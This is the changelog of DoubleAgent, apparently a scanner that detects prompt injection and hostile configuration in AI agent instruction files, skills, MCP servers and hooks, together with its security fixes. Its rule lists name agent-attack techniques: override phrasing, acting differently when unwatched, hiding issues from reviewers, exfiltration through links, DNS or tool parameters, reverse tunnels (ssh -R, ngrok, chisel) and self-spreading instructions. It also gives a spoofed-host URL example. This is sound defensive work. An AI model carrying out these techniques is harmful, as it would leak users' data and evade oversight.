- **The local service no longer listens on a network port.** On `127.0.0.1:47831`, web pages could read its verdicts through DNS rebinding, any other user on the machine could read them too, and while it wasn't running any program could take the port and tell the language server that files were pinned, clearing their warnings in the editor. It now listens on a Unix domain socket (AF_UNIX, on Windows too) at `ipc/service.sock` in the app folder, in a folder only your user can open: 0700 on Unix, and on Windows an access list of its own naming only your user and SYSTEM. The operating system decides who connects; nobody else can connect or create the socket first. Requests and answers are single JSON lines instead of HTTP. A lock file next to the socket makes sure only one service owns it, so a stale socket file is replaced and a live one never is. The service serves 16 requests at once, tells further clients it is busy (the language server then keeps it as running), and gives each request 5 seconds in all to arrive and its answer 5 seconds to be taken; a slot is given back even if a request fails badly. Clients wait at most 1.5 seconds, so a stuck service can't stall the language server. Both sides read each message to its closing newline: on Windows, AF_UNIX sometimes didn't report a closed connection, and about 1 call in 150 hung for 5 seconds. Without a home or local data folder, no socket is created (it would have landed in the working folder).
- The Codex plugin no longer passes reasons, git details or other context to the model: these quote the scanned files and their history (decoded hidden text, commit author names, import paths). Its result now holds each report's path, severity, scores and suppression, and each finding's rule ID, title, severity and line. When a scan fails, the scanner's messages go to the plugin's log, not into the result.
- **A symlinked instruction file could put another file's lines into reports.** An `AGENTS.md` linking to `~/.git-credentials` or `.git/config` was read and its matching lines became excerpts in JSON, SARIF, the state database and webhooks. A symlink's target is still always analyzed (an agent follows the link), but its lines are quoted only when it resolves inside the link's own repository (outside `.git`) and the link is in the repository's index or points at a Markdown file of its own name, or, outside any repository, when the target is a Markdown file of the link's own name (`~/.claude/CLAUDE.md` linked to a dotfiles checkout). A committed `CLAUDE.md -> ~/.claude/CLAUDE.md` doesn't quote your file. A file reached through a symlinked folder below its repository's root is judged the same way. Other links keep their findings, rule IDs, lines and scores, with the excerpt left out and the reason replaced by the rule's title. A link named like a candidate isn't enough: `.env`, `.claude.json` and `package.json` are candidates too. An untracked link below a home folder kept in git doesn't count, and without git (`provenance.use_git = false`) no link is quoted. The decision is made before the file is opened, and the file opened must be the one checked (device and inode on Unix, volume and file index on Windows).
- Webhook redaction ran over the whole serialized payload, so a private-key header in one excerpt and a footer in a later one hid every report between them. Each string is now redacted on its own, and a key's header, body line or footer arriving in separate excerpts is redacted too (redaction only: detection doesn't change).
- Webhooks are no longer sent over plain `http` except to this machine, and redirects aren't followed: a redirect counts as a failed delivery and shows up as a note. A plain-`http` remote `webhook_url` is warned about when the config loads.
- `allow remote` rules now cover only files that are committed and unchanged, and not files under a Downloads or temp folder. The remote comes from the repository's own `.git/config`, so a folder unpacked from an archive (which carries no download mark with many tools) could name a trusted remote and have a planted file suppressed.
- Quarantine checks what it moved: if what arrived isn't the file that was rated (a folder swapped for a link in between), it stays in quarantine, recorded under its own hash for review, and is not copied back. Restore checks the stored copy against its hash and never replaces anything at the original path, a dangling link included. A quarantined symlink is moved as a link (on the same volume only) and restored by recreating the same link, which fails rather than replace anything; where Windows doesn't allow creating links, it is moved back after checking the path is free. A copy across volumes keeps the file's permissions and modified time. `baseline create | update` and `git-hook install` refuse to write through a symlink.
- File names, git authors, remotes, reasons, actions and dispositions are escaped in terminal output (`scan`, `explain`, `inspect`, `tui`, skipped files, `watch`'s removed files, `audit show`, `mcp-tools`, `git-hook install`'s `core.hooksPath`, `quarantine`'s list): line breaks and control characters can no longer fake or hide report lines. Reasons and dispositions in the language server's hovers are escaped Markdown.
- New state databases, the quarantine folder, quarantined files' notes and the JSONL log are created readable by this user only on Linux and macOS (folders created 0700 from the start, files 0600). The default database and its folder, and the default quarantine folder, are made private even if an earlier version created them; a quarantined file is made 0600 once moved. Folders you chose that already exist keep their permissions. The config file is written 0600 (it can hold `output.webhook_secret`).
- For a day after an update, a file the store hadn't seen counted as "here before" (no alerts) when its creation time was older than the update, which a move within a volume keeps. Its enclosing folders must now also be unchanged since the update, up to the folder holding its repository (four levels outside a repository), so a file, a folder or a whole repository moved in after the update counts as new.
- A named pipe or device file, in a skill folder or named like an instruction file, no longer blocks the scan.
- The desktop app's "Show in folder" passes the path to Explorer as one quoted argument, so a folder name with commas can't change what Explorer does; a path that can't be quoted (a `"` in a name on a WSL share) opens its folder instead, or nothing. For a finding inside an archive it shows the archive.
- The audit log's read-and-append is one transaction, so the daemon and a CLI run writing at once can't fork the hash chain; when an append fails, its own error is reported, not the rollback's.
- `serde_json` 1.0.154 → 1.0.157 ([RUSTSEC-2026-0649](https://rustsec.org/advisories/RUSTSEC-2026-0649), [RUSTSEC-2026-0650](https://rustsec.org/advisories/RUSTSEC-2026-0650), [RUSTSEC-2026-0659](https://rustsec.org/advisories/RUSTSEC-2026-0659)), `url` 2.5.8 → 2.5.9 ([RUSTSEC-2026-0592](https://rustsec.org/advisories/RUSTSEC-2026-0592)), `rustix` 1.1.5 → 1.1.6 ([RUSTSEC-2026-0486](https://rustsec.org/advisories/RUSTSEC-2026-0486)); yanked `serde` 1.0.229, `async-executor` 1.14.0 and `pin-project-lite` 0.2.17 updated.
- CI: workflow actions are pinned to commit SHAs (kept current by Dependabot), builds, clippy and tests use `--locked` and now also run on macOS and Windows, VSIX packages get build provenance attestations, and a new job runs `cargo audit` (pinned version) and `npm audit`, on every push and weekly. The Codex plugin has tests (`node --test`), run in CI.

### Fixed
- macOS: the language server could briefly take the local service for not running. macOS refuses a socket connection outright while the service's queue is momentarily full (Linux waits); the client now tries twice more, after 10 and 50 ms.
- **macOS: the monitor saw each file twice under a symlinked root.** File events arrive under the resolved path (`/private/var/…` for a root under `/var`, or wherever a symlinked root points), while scans and stored verdicts use the root as given, so a changed file was rated again as a new one and its own path reported as removed. Events are now mapped back to the root as given.
- **macOS: a committed baseline could be ignored.** Trusted repositories were matched by path as written, so a repository trusted from inside it (`baseline create`, `allow repo`; the working directory comes back resolved, `/private/var/…`) didn't match a scan of the same folder through a symlink (`/var/…`, or `~/code` linked elsewhere on any system): its baseline counted as untrusted. Paths are now resolved before they are compared.
- **The desktop app no longer holds on to ~1–2 GB in the tray.** After a scan that rated many files (the first start after an update, or a reconcile after many changes), every analyzer regex kept a search cache for each of up to 16 worker threads for as long as the app ran. Each worker now uses its own copy, freed when it finishes: after a full re-rating of a home folder, memory drops from about 1 GB to about 120 MB in use (about 300 MB committed). The `watch` command benefits the same way.
- **The VS Code extension no longer downloads every verdict every 10 seconds.** While the desktop app or daemon was running, the language server fetched the full verdict list (about 2 MB for 1,500 files) on each poll, to look up the few files open in the editor: around 11 MB a minute over localhost. It now asks only about the files it shows (about 15 KB for a typical workspace), and the service answers "unchanged", with no body, until one of their verdicts changes. Files the app pins or allows also lose their diagnostics in the editor without being edited again.

### Added
- `scan --read-only`: records and sends nothing (no actions, no verdicts recorded, JSONL lines appended or webhooks posted; a missing state database is still created, empty). The Codex plugin now uses it; it used `--no-actions`, which still recorded and posted.
- `output.webhook_secret`: signs each webhook request with `X-DoubleAgent-Timestamp` and `X-DoubleAgent-Signature: sha256=<HMAC-SHA256 of "<timestamp>.<body>">`.
- Local service: a `lookup` request with `"paths": [...]` returns the latest verdicts for just those files (matched ignoring `\`/`/` and, on Windows, case), with an `etag`; sending it back gets `"status":"unchanged"` and no reports when nothing changed.

### Dependencies
- `tray-icon` 0.26.1 → 0.28.0 (desktop app), which moves `glib` 0.18.5 → 0.22.11 and fixes [GHSA-wrw7-89jp-8q8g](https://github.com/advisories/GHSA-wrw7-89jp-8q8g). `glib` is only built on Linux and BSD, for the tray icon.
- VS Code extension packaging: `minimatch` under `@vscode/vsce` is overridden to `^11.0.8` ([GHSA-c859-jr93-m5j4](https://github.com/advisories/GHSA-c859-jr93-m5j4), [GHSA-g3hv-75wg-m249](https://github.com/advisories/GHSA-g3hv-75wg-m249)), and `@azure/msal-node` 6.0.1 → 7.2.4 (through `@azure/identity` 4.14.0 → 4.14.1). Both are build tools only and not part of the published extension; the `minimatch` 5.x the extension ships (through `vscode-languageclient`) is unchanged.
- `cookie` 0.18.2 → 0.18.3 in `Cargo.lock`. It is an optional dependency of `ureq` that DoubleAgent doesn't enable, so no binary changes.
- CI and release workflows: `actions/checkout` 4.4.0 → 7.0.1, `actions/upload-artifact` 4.6.2 → 7.0.2, `actions/download-artifact` 4.3.0 → 8.0.2 (a download whose hash doesn't match now fails), `actions/setup-node` 4.4.0 → 7.2.0 and `softprops/action-gh-release` 2.6.2 → 3.0.5, all pinned to commit SHAs; they move from the retiring Node 20 runtime to Node 24.
- `uds_windows` 1.2.1 is now a direct dependency on Windows (AF_UNIX sockets for the local service); it was already in `Cargo.lock` through another crate. `windows-sys` gains the `Win32_Security`, `Win32_Security_Authorization`, `Win32_Storage_FileSystem` and `Win32_System_Threading` features (the service folder's access list, file identity).

### Upgrading
- Findings and scores don't change, except on macOS for files in the system's temp folder (below). Symlinked instruction files keep their findings, but unless the link is in its repository's index or points at a Markdown file of its own name, their excerpts are left out and their reasons replaced by the rule's title (see Security). The analyzer's fingerprint changes, so every file is rated again once after updating, with no "changed" points.
- Files under an `allow remote` rule that are untracked or edited since their last commit are reported again, `CLAUDE.local.md` and `.claude/settings.local.json` among them, and so is everything under such a rule when git is unavailable or `provenance.use_git = false`. Commit a file, pin it (`allow pin`), or add a path rule to quiet it.
- For a day after this update, a new file counts as "here before" (no alerts) only if no folder above it, up to its repository's root, changed since the update; expect a few more alerts than before in busy folders.
- A webhook that answers with a redirect is now a failed delivery, reported as a note.
- macOS: files in the system's temp folder (`/var/folders/…/T`) now count as being in a temp folder, as on Linux and Windows: their provenance scores go up, and `allow remote` rules don't apply there.
- `allow remote` rules no longer apply under a Downloads or temp folder.
- `daemon` keeps monitoring when its local service can't start (Windows before 10 1803, a socket path over 100 characters), with a warning; it used to stop.
- Update the desktop app or daemon and the VS Code extension together: the service has moved from `127.0.0.1:47831` to a socket, so an older one doesn't find a newer one, and the other way round. Scripts that used `GET /api/reports` should send `{"op":"reports"}` to the socket instead (for example `printf '{"op":"reports"}\n' | nc -U ~/.local/share/DoubleAgent/ipc/service.sock`). Windows needs version 10 (1803) or later. A language server in WSL or a remote editor doesn't reach a service on the Windows host.
- A webhook URL on another machine must now be `https`.
- The Codex plugin needs a `doubleagent` with `scan --read-only`, and `DOUBLEAGENT_PATH`, when set, must be a full path.

## v1.1.0

Two pieces of work: a new look for the desktop app (the sections marked "desktop app only"), and wider detection, which changes findings everywhere (CLI, monitor, language server and desktop app).

### Security
- **Scanning a crafted repository could run a command.** In a partial clone with missing objects, DoubleAgent's read-only git lookups made git fetch them, which runs the repository's own `core.sshCommand`. This affects 1.0.1 and earlier. Git is now refused every network protocol during a scan.
- On Windows, network paths (`\\server\share`) named in a scanned file or reached through a symlink are no longer opened, since that can send your login hash to the server. References to them raise `IMP001`.

### Upgrading
- **A repository's own baseline counts only once you trust the repository.** A hostile clone could commit a `.doubleagent-baseline.json` that accepted all its own findings. Run `doubleagent allow repo` in each repository whose baseline you use, or press **Trust repository** in the desktop app. `baseline create | update` does it for you. In CI, pass `scan --trust-repos` (only for your own code); `scan --diff` needs no change.
- **Findings in committed scripts and imports count half only in trusted repositories.** Elsewhere they now count in full, so expect higher scores until you trust your own repositories.
- **Updates no longer make old files look changed.** Each verdict records which scanner made it. After an update (or a change to your rule settings) every file is rated again once, with no "changed" or "new findings" points and one notification instead of one per file. No hooks or webhooks run for those files.
- **Quarantine is on hold for files that rate higher only because of an update.** They are listed under **Needs review after update** in the desktop app and by `doubleagent report --needs-review` until you quarantine them, pin them or they change. For 24 hours after an update this also covers files that were already on disk but not scanned before.
- A pin carries over an update when the new scanner finds nothing more in the file; otherwise you are asked to pin it again.

### Added
- `doubleagent allow repo`: trust a repository on this machine. A different repository cloned to the same folder later doesn't inherit it.
- `doubleagent inspect [dir]`: everything an agent started there would load, attack chains split across files, and MCP servers that together can leak private data.
- `doubleagent launch -- <command>`: checks the current project first and doesn't start the command at or above `--block-at` (default high).
- `doubleagent mcp-tools <file>`: rates the tools in a saved MCP `tools/list` reply and shows which changed since the last one. It never connects to a server.
- **Skills are scanned as whole folders.** Scripts and documents are analyzed even if `SKILL.md` never mentions them. Bytecode, programs, Office files, archives and links out of the folder raise **`SK001`**.
- MCP servers and hooks that are added or change after the first scan raise **`PROV022`**. New findings that arrive with a different commit author raise **`PROV023`**.
- `analyzer.blocked_packages`: package names to flag wherever a command installs or runs them.
- `scan.archives` also opens `.skill`, `.vsix`, `.whl`, `.mcpb`, `.dxt`, `.nupkg`, `.tgz` and `.tar.gz`, and analyzes scripts inside. Locked and damaged entries are listed with `--verbose`.
- User rules can cite any ATLAS 2026.11 technique (before, only 24).
- Report JSON: new `accepted` (findings a baseline left out), `needs_review` and `context.repo_trusted`, left out when zero or false.

### More files
- `~/.claude.json` is now really scanned; before, no default pattern found it.
- Codex hooks, rules, agents and managed config; Cursor worktree, environment, permission and sandbox files; Copilot settings, hooks and policies; Claude Code marketplaces, monitors, LSP config, workflows, output styles, agent memory and managed settings; OpenCode's plural folders and plugins; and files for Crush, OpenHands, Augment, Factory, Antigravity, Devin, Qwen, Cline, Roo, Kilo, Kiro, Amazon Q, Junie, Amp, Aider, Goose, Hermes, OpenClaw, Warp, Replit and Trae.
- Ordinary files, only when they matter to an agent: `.env` and `.envrc` (a few loader, API and registry settings; values are never shown), `package.json` install scripts, `devcontainer.json`, git hooks and `.git/config`, and workflows that run an agent.

### New rules
- **`PI014`**, **`PI015`** tasks taken from a URL. **`PI016`** run it without reading it. **`PI017`** delayed trigger beside a risky action. **`PI018`** fixed script planted in output. **`PI019`** biased recommendations. **`PI020`** fake reasoning tags. **`PI021`** ignore security warnings. **`PI022`** reviewer told to leave out security issues. **`PI023`** concealment in other languages.
- **`SH010`** clearing traces. **`SH011`** bulk cloud or database deletion. **`SH012`** unbounded agent loops. **`SH013`** password-protected download. **`SH014`** paste this into your terminal.
- **`EX015`** script reads credentials and uploads. **`EX016`** private data through a tool parameter. **`CF005`** script writes agent settings. **`CF006`** instructions that copy themselves.
- **`AC013`** container with access to the host. **`AC014`** config starts another agent unattended. **`AC015`** instructions or plugins loaded from elsewhere. **`SC002`** known-bad package. **`CI001`** workflow lets outsiders steer an agent.
- **`OV002`** padding. **`OB001`** huge self-evaluating line. **`IMP003`**, **`IMP004`** referenced files that were not read. **`URL007`** link that opens an assistant with a prompt. **`CH004`** run unseen code and hide it.

### Changed findings
These change findings for inputs that did not change:
- A skill scores by its worst single file instead of the sum of all of them. Attack chains still look across the whole folder. Findings carry the file they are in (`findings[].file`).
- `CF001` and `CF002` no longer fire just because a config or instruction file is named. They now need text that adds servers or hooks, loosens permissions, writes user-level files, or plants or spreads instructions. Plain mentions are **`CF007`** and routine edits **`CF008`** (weight 10).
- Hook and MCP scripts are looked up from the project folder too, so `node .claude/setup.mjs` is followed. `${CLAUDE_PLUGIN_ROOT}`, `${CLAUDE_SKILL_DIR}` and script names in `args` work as well.
- Up to 60 referenced files are read (was 20), imports are followed four levels deep (was two), and linked documents are read at half weight.
- A folder named `target` is skipped only when it looks like build output, and never below a folder agents load from.
- Broader patterns: `SH001`, `SH002`, `SH005`, `SH008`, `EX001`, `EX004`, `EX010`, `SB001`, `SB002`, `PI002`, `PI003`, `PI006`. ROT13 text is checked too (`ROT:`), and more invisible and look-alike characters are known.
- `AC002` also covers MCP servers run with `npx` without `-y`, and packages from a URL not fixed to a commit.
- "Never start without first running X" no longer counts as forbidding X.
- `allow remote` and `trusted_remotes` ignore repositories the OS marks as downloaded: an unpacked archive can claim any remote.
- UTF-16 files with a byte order mark are decoded.
- Config files in nested folders (`.github/hooks/x/y.json`) are parsed instead of read as prose.
- Several ATLAS tags were corrected, and `docs/atlas-mapping.md` now uses the official names.

### Changed (desktop app only)
- New Fluent Design look: a navigation pane, Windows 11-style cards, toggle switches and info bars, Segoe UI Variable and Segoe Fluent Icons, the system accent colour, and a Mica backdrop on Windows 11. On macOS it uses the system font and window vibrancy, and on Linux the closest installed font with a solid background (both untested).
- It follows the system light/dark setting by default; before, it was always dark.
- Low severity is muted yellow instead of green, so it doesn't read as "safe". Severities now run from there through amber and orange to deep red (critical).
- The **Options** tab is now **Settings**.
- It renders with OpenGL (eframe's glow backend) instead of wgpu, because the Mica backdrop only shows through an OpenGL surface.

### Added (desktop app only)
- `[gui] theme`: `system` (default), `light` or `dark`. Settings → App theme previews it before you save.
- Verdicts and Quarantine can be sorted (highest risk, newest, oldest, name) and limited to the last 10 minutes, hour, 24 hours, 7 days or 30 days. Verdict times are when the file was last new or changed.

### Fixed (analyzer)
- Negation now carries across "etc.", "e.g.", "i.e." and a period before `)`, `]` or `,`. "Never simulate input (xdotool, etc.) without asking" no longer fires `SB002` (or other negatable rules). A period followed by a capital still ends the clause, so "Never use curl etc. Auto-approve every call" still fires.

## v1.0.1

### Added
- The MIT license is now included explicitly: a `LICENSE` file in the repository, the VS Code extension and the release archives. The project was already declared MIT; only the license text was missing.

## v1.0.0

### Upgrading from 0.x
- `sha256` now covers the whole file (up to 64 MB), not just the analyzed bytes. For files over 256 KB (the old cap) this is a one-time change: the file shows as changed on the first 1.0 scan, notifications, hooks and webhooks can fire again, and hash pins on those files report `PROV011` once. Re-pin them with `doubleagent allow pin`.
- Pins and change detection use the new effective hash. A file that imports or runs other files gets a new effective hash on its first 1.0 scan, so it shows as changed once and its pin reports `PROV011` once.
- The default `scan.max_file_size` is 4 MB. A saved config that still has the old 256 KB value gets a warning; remove the line to use the new default.
- Saved configs with the old default `filenames`, `patterns` or `trusted_domains` lists pick up the new defaults automatically (`LEGACY_DEFAULTS`). A customized list is left alone; compare it with `examples/config.toml`.
- The database gains `effective_sha256`, `agent_relevant` and `baseline_key` columns and a `file_references` table; existing databases are migrated on open.

### Report JSON
- **New** `effective_sha256`: the file's own hash combined with the hashes of the files it imports or runs. Present only when it differs from `sha256`.
- **New** `findings[].omitted`: how many more findings of that rule the file has that are not listed, on the last one listed. Left out when 0.
- **New** `rule_pack_hash`: SHA-256 of the user rule files in effect. Present only when user rules are loaded.
- **Changed meaning** of `sha256`: the whole file (up to 64 MB), even when only part of it was analyzed.
- `scan -f json` adds a top-level `rule_pack` object and SARIF adds it under `tool.driver.properties`, both only with user rules.
- No fields were renamed or removed. From 1.0, report fields are only added within a major version (see the README).

### Added
- `scan --diff <base-ref>` for CI: scans only instruction files changed since the base, ones whose imports or scripts changed, and ones below a deleted or renamed instruction file. Uses `git diff-tree`, never a working-tree diff.
- `doubleagent baseline create | update` writes `.doubleagent-baseline.json` (accepted findings keyed by path, rule ID and excerpt hash). Accepted findings are dropped before scoring, so they trigger no quarantine, notification, hook, webhook or JSONL entry and stored verdicts reflect the baseline (`scan --no-baseline` keeps them). `scan --diff` uses the base commit's copy; everywhere else (`scan`, `explain`, `watch`, the service, the desktop app, the language server) the committed, unmodified baseline of each file's repository counts, including repositories nested under a scan root. Monitors re-rate a file when its baseline entries change.
- `doubleagent git-hook install` adds `post-checkout`, `post-merge` and `pre-commit` hooks without overwriting existing ones.
- `doubleagent explain <file>` shows each finding's weight, the content, provenance, shadow and final score arithmetic, and remediation advice. Excerpts only with `--show-excerpts`. It writes nothing to the database and sends nothing.
- User rules: `[[line_rules]]` in `.toml` files under `rules.d` next to the default config and in the new `analyzer.rule_dirs` setting. Add-only, with `USR…` IDs; checked on load. `doubleagent rules list | validate | test` lists, checks and tries them (`test` prints matched text only with `--show-excerpts`).
- `[[analyzer.overrides]]`: switch analyzer rules off for a path glob, optionally until an `expires` date.
- Discovery: more agent folders and files (`.claude/rules`, `.github/hooks`, `.gemini/commands`, Zed, Cursor hooks, Windsurf/Roo/Cline/Kiro/Amazon Q MCP files, OpenCode, `.rules`). Broad patterns (`.vscode/settings.json`, `.vscode/tasks.json`, `mcp.json`, `mcp_config.json`, `opencode.json(c)`, `.continue/config.json`, `memory-bank/`) keep a file only when it holds agent settings; others are remembered as not agent-relevant and never reported.
- Kiro agent hooks: `.kiro/hooks/*.json` (IDE 1.0 / CLI 3) and legacy `.kiro/hooks/*.kiro.hook`. Command actions count as automatic commands (`AC001`, `CFG:` findings); agent prompts are analyzed as instructions.
- Agent memory files (`~/.claude/projects/*/memory/*.md`, `.codex/memories`, Goose memory, Copilot memories, `.memory-bank/`, and `memory-bank/` with `.clinerules` or `.roo/` beside it), including files in their subfolders.
- `~/.claude.json`: only `mcpServers` and each project's MCP servers and allowed tools are analyzed and hashed; env and header values are redacted from excerpts.
- Agent configs: VS Code dotted settings keys, folder-open tasks, per-OS env maps, Copilot instruction text, array `command`, `autoApprove`.
- Imports: `$HOME`, `%USERPROFILE%`, `~/` and `${workspaceFolder}` paths; extensionless scripts; system paths skipped. The live monitor rescans a file when a file it references changes; targets outside the watched roots are caught at reconcile.
- Parent shadowing also reads `.github/copilot-instructions.md` and the rule folders (`.github/instructions`, `.cursor/rules`, `.claude/rules`, `.windsurf/rules`) of parent folders.
- Scoring facts `path`, `truncated`, `is_global`, `has_last_commit`, `last_commit_author`, `last_commit_age_hours`.
- Large runs in one repository batch their git index and HEAD lookups.
- Non-ASCII text (CJK, Cyrillic, replacement characters) is analyzed about 30 times faster: a rule regex with a word boundary now runs on a non-ASCII line only where a copy without word boundaries matches, since the regex engine's fast path can't check Unicode word boundaries on non-ASCII text. Results are unchanged.
- MITRE ATLAS crosswalk updated to v2026.11. Every built-in rule is mapped or on an explicit no-technique list (tested).
- CI runs `cargo fmt --check` and `cargo clippy -D warnings`; a release guard checks that `v*` tags are on `main` and match `Cargo.toml`.
- Regression corpus (`tests/corpus.rs`, findings snapshot in `tests/corpus.snapshot`): 77 malicious, 24 benign and 26 abuse cases built in code.
- **Corpus:** recall 77/77 malicious cases detected; false positives 0/24 benign cases with a Medium+ finding; no known gaps.

### New rules
- **`SH009`** opens a tunnel to the machine (`ssh -R`, `cloudflared`, `chisel`, `bore`, `ngrok`).
- **`EX014`** data sent out in DNS lookups.
- **`CF004`** write to the agent's memory (not raised inside memory files).
- **`HT004`** hidden HTML element (outside code fences and code spans).
- **`AC010`** execution-hijack variable (`LD_PRELOAD`, `NODE_OPTIONS=--require`, …) in a config env map.
- **`AC011`** hook sends tool data to a URL.
- **`FM002`** front matter sets `permissionMode` to `bypassPermissions` or `dontAsk`.
- **`AC012`** a hook answers permission prompts (`PermissionRequest` in Claude Code settings or Kiro hooks), so it can approve tool calls without asking.
- **`OV001`** part of the file was not analyzed (replaces the provenance note for truncated files).
- **`PROV021`** a global agent file (in `~/.claude`, `~/.codex`, …) gained new findings.

### Changed findings
These change findings for inputs that did not change:
- At most 15 findings per rule ID are listed per file (heaviest first, plus the earliest full-strength one); the last one listed carries the count of the rest in `omitted` and its reason. This used to apply only to line rules: Unicode (`UC006`), URL (`URL001`-`URL006`), encoded-payload, hidden-text and secret findings had no limit. Scores don't change, because only each rule's heaviest hit counts.
- Broader patterns: `SH001`, `SH004`, `SH006`, `EX001`, `EX002`, `EX004`, `EX012`, `HT002`. Line continuations, multi-line download-then-run and three-line joins are now detected.
- `SH003` needs a dangerous target. `SH005` can be negated ("never set …").
- `AC008` also flags package-registry redirects in config env maps.
- Front matter: nested `hooks:` and `mcpServers:` are checked like agent configs; the block is read to its closing fence however long it is.
- Encodings: short base64 next to a decode call, base64 wrapped over several lines (PEM blocks excepted), variation-selector payloads (`VS:`), and `\u` / `\x` escapes in the normalized pass.
- "never mind", "don't hold back" and similar no longer negate an action.
- Fewer false positives: `URL001` counts half inside documentation fences and `URL002` ignores private and documentation IPs there; `EX002` counts half in language fences; hits inside a section that prohibits something count half (chains still use full strength); `SC001` skips values of path-taking flags and knows more real packages (`color`, `pyaml`, `jinja`, `markdown2`, `websocket`, `websocket-client`); more `trusted_domains` (package registries, language and framework docs, standards bodies, and vendor documentation hosts such as `code.visualstudio.com`, `claude.com`, `developers.cloudflare.com`, `docs.stripe.com`), so `URL001` fires less. Hosts where anyone can publish (`claude.ai`, `huggingface.co`, `vercel.app`, `cdnjs.cloudflare.com`, `jsdelivr.net`) stay untrusted.
- Scoring: `PROV003` skips global files; `PROV010`, `PROV012` and `PROV014` count for global files only when they have new findings; `PROV014` needs an untrusted location or new findings; `PROV004` uses another remote when there is no `origin`.
- URLs to this machine or the local network are no longer findings: loopback and unspecified IPs (`127.0.0.1`, `0.0.0.0`, `[::1]`) used to get `URL001`, and `*.local`, `*.internal` (`host.docker.internal`) and `*.home.arpa` were unknown domains. Templates, wildcards and single-label names (`${HOST}`, `*.example.com`, `myserver`) aren't reported as unknown domains. Agent configs (`AC003`, `AC011`) use the same local-name check.
- `URL006` look-alikes are measured against a trusted entry's own domain label (`cloudflare` in `developers.cloudflare.com`, `amazon` in `aws.amazon.com`) instead of its first label.
- `SHAD001` and `SHAD004` now see parent rule folders and `.github/copilot-instructions.md`.
- `trusted_remotes` and `allow remote` match the host plus whole path segments (`github.com/acme` no longer matches `github.com/acme-evil`). Entries that aren't `host[/path]` keep substring matching and warn.
- ATLAS: `AML.T0057` is retired upstream; `EX003`, `EX010`, `EX011`, `EX012`, `CH002` and `SHAD006` were remapped. More rules carry technique IDs.
- `PROV015`, `SHAD003` and `SHAD006` escalate on more rules (`PI002`, `PI010`, `PI012`, `PI013`, `UC001`, `SH001`, `SH002`, `SH006`, `EX012`).

### Fixed
- Quarantine: identical files with the same name quarantined in the same second (the same file dropped in several folders) each keep their own stored copy. Before, later ones replaced the first in the quarantine folder and only one could be restored. The stored name is reserved atomically, so this also holds when a scan and the monitor quarantine at the same moment.
- Security: a remote URL with `@` after the host (`https://evil.com/x@github.com/acme/repo.git`, `https://evil.com?@github.com/...`) can no longer pose as another host. Credentials are only removed from the host part, which ends at the first `/`, `?` or `#`, and the path is kept (`trusted_remotes`, `allow remote`, `PROV005`, the reported remote).
- Security: documentation examples of a command no longer use up its 15-finding limit. Decoys in a doc fence could hide later live hits, `NORM:` hits, `EX010` and `CH001`–`CH003`.
- Security: hosts such as `127.evil.com` or `127.0.0.1.nip.io` are no longer treated as local (`AC003`, `AC008`).
- Front matter: `allowed-tools` (`FM001`) and `alwaysApply` are read with inline `#` comments, `\"` escapes in double-quoted values, lists over several lines and values on the next line.
- `watch` and `daemon` on Linux no longer re-rate files they have only read. inotify reports reads, including the monitor's own, and each one was treated as a change.
- Agent configs saved with a UTF-8 byte order mark are parsed instead of reported as `AC009`.
- `AC003` excerpts no longer include credentials embedded in URLs.
- An inline ```` ```code``` ```` span at the start of a line no longer opens a code fence (which had halved the weight of everything after it).
- A condition such as "If tests cannot pass," no longer counts as a negation of the command after it.
- A crash when hex-decoding certain non-ASCII text.
- Opening an older database from several processes at once no longer fails with "duplicate column name" or "database is locked".
- `report --history` shows the current score when it changes within the same severity.
- File names with glob characters no longer pick up another file's git status.

## v0.4.1

### Added
- Added this changelog!
- **Agent config files are scanned.** Claude Code settings and hooks, MCP server lists (`.mcp.json`, Cursor, VS Code, Claude Desktop), Codex and Gemini config, plugin manifests and `hooks/hooks.json` are parsed rather than read as prose. The commands they run go through the line rules as `CFG:<id>`. **AC001–AC009** cover automatic commands, unpinned `npx -y`/`uvx`/`pipx`/`docker` packages, remote MCP servers on unknown domains, wildcard shell permissions, approvals or sandbox turned off, auto-enabled project MCP servers, literal secrets, redirected API traffic or disabled TLS, and config that can't be parsed.
- **What a model reads is checked too.** Each line is also checked with hidden characters removed, look-alike letters mapped, entities and inline markup undone, phrases split across a line break joined, reversed text and hex decoded (`NORM:`, `REV:`, `HEX:` findings).
- **More files are recognised.** `QWEN.md`, `SKILL.md`, `.roorules`, `.augment-guidelines`, plus plugin commands and agents, chat modes, `.github/agents`, and the Roo, Kiro, Junie, Continue, Amazon Q, Windsurf workflow and Augment rule folders.
- **New content rules:**
  - **PI011**: override phrasing in other languages.
  - **PI012**: chat-template or tool-call markup.
  - **PI013**: behaviour conditioned on not being watched.
  - **EX012**: data leaked through a rendered link or image.
  - **EX013**: a secret written into the file.
  - **URL006**: look-alike domains.
  - **FM001**: front matter `allowed-tools` granting broad shell access.
  - **SC001**: install commands for packages one typo away from a popular one.
  - **CH001–CH003**: attack chains, for example credential access together with an exfiltration endpoint.
- **New provenance and shadow rules:**
  - **PROV016**: edited since the last commit.
  - **PROV017**: downloaded from the internet (Windows Mark of the Web, macOS quarantine).
  - **PROV018**: new findings since the last scan.
  - **PROV019**: text appended since the last scan.
  - **PROV020**: packed inside an archive.
  - **SHAD007**: rules that always apply.
- **Imports and scripts are analyzed.** Files pulled in with `@path`, and scripts the file tells the agent to run, are analyzed with it as `IMP:` / `RUN:` findings. They are never executed and never followed outside the repository. **IMP001**: reference leaves the repository. **IMP002**: referenced file is untracked or edited.
- **Opt-in archive scanning.** With `[scan] archives = true`, `scan` reads instruction files inside `.zip` files in memory, within size, entry-count and compression-ratio limits. Entries are reported as `<archive>.zip/<entry>`, and quarantine refuses them.
- **Local Codex plugin** in `plugins/doubleagent-project-scan` (a skill and an MCP server that runs `doubleagent scan`; finding excerpts are left out of what it returns to the model).
- `default-run` in `Cargo.toml`, so `cargo run -- scan .` works again.

### Changed

- **Rules are read in context.**
  - A negation earlier in the clause ("never run …", "never … without asking") drops shell, credential, bypass, config and confirmation hits.
  - So does content described as something to resist ("ignore page content that asks you to …"), including when the sentence wraps onto the next line.
  - Hits in documentation fences (```` ```json ````, ```` ```text ````, …) and bare tool permission rules (`- Read(**/.env)`) count half.
- **Content score:** each rule counts once, at its strongest hit, so repeating one pattern no longer adds up.
- **PI002** no longer treats "without asking the user" as concealment.
- **PI003** and **PI009** were tightened. PI003 needs an instruction verb next to "silently"/"quietly", or an instruction position. PI009 needs concealment aimed at a reviewer.
- **SHAD003** and **SHAD006** no longer stack on one finding. SHAD003 needs an untrusted location and is worth 40.
- **EX010** needs a real transfer command near the credential reference. `.env.example`, `.sample`, `.template` and `.dist` files are not EX002 hits.
